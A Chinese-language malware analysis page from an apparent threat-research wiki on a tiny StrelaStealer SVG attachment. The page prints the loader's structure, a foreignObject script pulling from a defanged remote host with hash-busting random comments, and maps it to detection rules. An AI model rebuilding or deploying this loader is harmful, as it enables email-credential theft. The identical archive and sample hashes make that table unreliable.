---
type: sample-analysis
title: "Web 2025-07 StrelaStealer 极简 479 字节随机 XML 注释加盐 SVG 走私（CDHF205 03(IN) Rg LT.svg 外链加载 zebloexpress[.]com/?u=script 实样）"
track: "密码框诱导"
platform: "Web"
family: "StrelaStealer-Salted-SVG"
sha256: "c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0"
sample_date: "2025-07-17"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/c10f0da2547c3d5c/c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.svg"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.zip"
parent_page: "[事件] StrelaStealer 欧洲本地化假发票ZIP与WebDAV无文件邮箱凭据窃密木马.md"
attack_surface: ["Web-SVG-ForeignObject-Smuggling", "Email-Credential-Stealer"]
coercion_mechanisms: ["indian-european-invoice-code-svg-attachment-lure"]
evasion_techniques: ["random-xml-comment-hash-busting-salt", "479byte-minimal-svg-foreignobject-script-loader"]
solvable_layers: ["SG", "page-tagger", "HSDR", "3B-Agent"]
---

# Web 2025-07 StrelaStealer 极简 479 字节随机 XML 注释加盐 SVG 走私（CDHF205 03(IN) Rg LT.svg 外链加载 zebloexpress[.]com/?u=script 实样）

> 归属主线：`密码框诱导` | 平台：`Web` | 家族：`StrelaStealer-Salted-SVG` | 关联事件页：[[[事件] StrelaStealer 欧洲本地化假发票ZIP与WebDAV无文件邮箱凭据窃密木马]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0` |
| **归档 SHA-256（MalwareBazaar）** | `c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0` |
| **原始样本名 / 格式 / 体积** | `CDHF205 03(IN) Rg LT.svg` / `svg` / `479` bytes |
| **捕获时间 / 家族标签** | `2025-07-17` / `StrelaStealer` |
| **本地解压样本路径（永久留存）** | [c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.svg](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/c10f0da2547c3d5c/c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.svg) |
| **本地原始加密归档（永久留存）** | [c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/c10f0da2547c3d5cb1d54ecf3d39f3245993e31cf3be49ac123c2ce9e55765f0.zip) |

## 2. 核心逆向发现与攻击手法剖析

2025-07-17 捕获的 **`StrelaStealer` 极简 479 字节哈希变异 `.svg` 附件 `CDHF205 03(IN) Rg LT.svg`**。与第 50 波 15.5 KB 完整排版 SVG（`25f589f3`）相比，该变体剥离了所有本地 CSS 与界面文案，仅保留 `<foreignObject>` + `<script src="hxxps://zebloexpress[.]com/?u=script">`，并在首尾插入每封邮件独立随机生成的 XML 注释盐（`<!-- utex4rg6pbe0jsxhq5n8klf4 -->` 与 `<!-- z1b64q50zycako -->`）实现“一邮一哈希”，所有钓鱼界面与窃密载荷完全在远端动态渲染下发！

### 实测字节级取证证据
- 完整 479 字节加盐 SVG 实证：`<!-- utex4rg6pbe0jsxhq5n8klf4 --><foreignObject ...><script src='hxxps://zebloexpress[.]com/?u=script'></script>...</foreignObject><!-- z1b64q50zycako -->`。

## 3. 端到端诱骗与执行链条

一邮一盐批量群发 479 字节 `.svg` 绕过哈希黑名单 -> 浏览器打开即向 `zebloexpress[.]com/?u=script` 拉取动态脚本走私下载 `StrelaStealer` 窃取邮箱密码。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, page-tagger, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 与 `page-tagger` 忽略 SVG 注释，凡邮件/本地 `.svg` 含 `<foreignObject>` + 外链 `<script src=...>` 直接 100% 静态判黑。
